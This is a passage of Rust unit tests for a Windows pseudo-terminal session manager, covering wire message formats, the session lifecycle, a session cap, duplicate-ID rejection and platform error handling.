        assert!(parse_resize_args("a b 132 43").is_err());
    }

    // ── wire messages ──────────────────────────────────────────────────

    #[test]
    fn wire_messages_are_pipe_delimited() {
        assert_eq!(wire_pty_out("p1", b"hi"), format!("PTY_OUT|p1|{}", BASE64.encode(b"hi")));
        assert_eq!(wire_pty_exit("p1", 7), "PTY_EXIT|p1|7");
        assert_eq!(wire_pty_opened("p1", 120, 30), "PTY_OPENED|p1|120|30");
    }

    // ── manager state machine ──────────────────────────────────────────

    #[test]
    fn register_write_resize_close_cycle() {
        let mut m = PtyManager::new();
        let meta = m.register("p1", "cmd", 120, 30, fake());
        assert_eq!(meta.status, PtyStatus::Alive);
        assert_eq!(m.list().len(), 1);

        m.write("p1", b"dir\r\n").unwrap();
        m.resize("p1", 200, 60).unwrap();
        let listed = &m.list()[0];
        assert_eq!((listed.cols, listed.rows), (200, 60));

        let closed = m.close("p1").unwrap();
        assert_eq!(closed.status, PtyStatus::Exited);
        assert!(m.list().is_empty(), "closed sessions leave the registry");
    }

    #[test]
    fn unknown_ids_error_cleanly() {
        let mut m = PtyManager::new();
        assert!(m.write("nope", b"x").is_err());
        assert!(m.resize("nope", 80, 24).is_err());
        assert!(m.close("nope").is_err());
    }

    #[test]
    fn note_exit_marks_session_and_blocks_writes() {
        let mut m = PtyManager::new();
        m.register("p1", "cmd", 120, 30, fake());
        m.note_exit("p1", 0);
        let meta = &m.list()[0];
        assert_eq!(meta.status, PtyStatus::Exited);
        assert_eq!(meta.exit_code, Some(0));
        assert!(m.write("p1", b"x").is_err());
        assert!(m.resize("p1", 80, 24).is_err());
        // Closing an already-exited session still succeeds (removal).
        assert!(m.close("p1").is_ok());
    }

    #[test]
    fn open_reap_and_cap() {
        let mut m = PtyManager::new();
        for i in 0..MAX_PTY_SESSIONS {
            m.register(&format!("p{}", i), "cmd", 80, 24, fake());
        }
        // All alive: cap enforced.
        let (tx, _rx) = mpsc::channel(1);
        let r = m.open("overflow", "cmd", 80, 24, tx.clone(), 1);
        assert!(r.is_err());
        // Marking one exited lets open() reap it and succeed or fail only
        // on the platform backend; on non-Windows the backend itself errors.
        m.note_exit("p0", 0);
        let r = m.open("fresh", "cmd", 80, 24, tx, 1);
        #[cfg(not(target_os = "windows"))]
        assert!(r.unwrap_err().contains("Windows"));
        #[cfg(target_os = "windows")]
        drop(r);
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn non_windows_open_returns_clear_error() {
        let mut m = PtyManager::new();
        let (tx, _rx) = mpsc::channel(1);
        let err = m.open("p1", "powershell", 120, 30, tx, 1).unwrap_err();
        assert!(err.contains("Windows"), "unexpected error: {}", err);
    }

    #[test]
    fn duplicate_id_rejected() {
        let mut m = PtyManager::new();
        m.register("p1", "cmd", 80, 24, fake());
        let (tx, _rx) = mpsc::channel(1);
        assert!(m.open("p1", "cmd", 80, 24, tx, 1).is_err());
    }
}
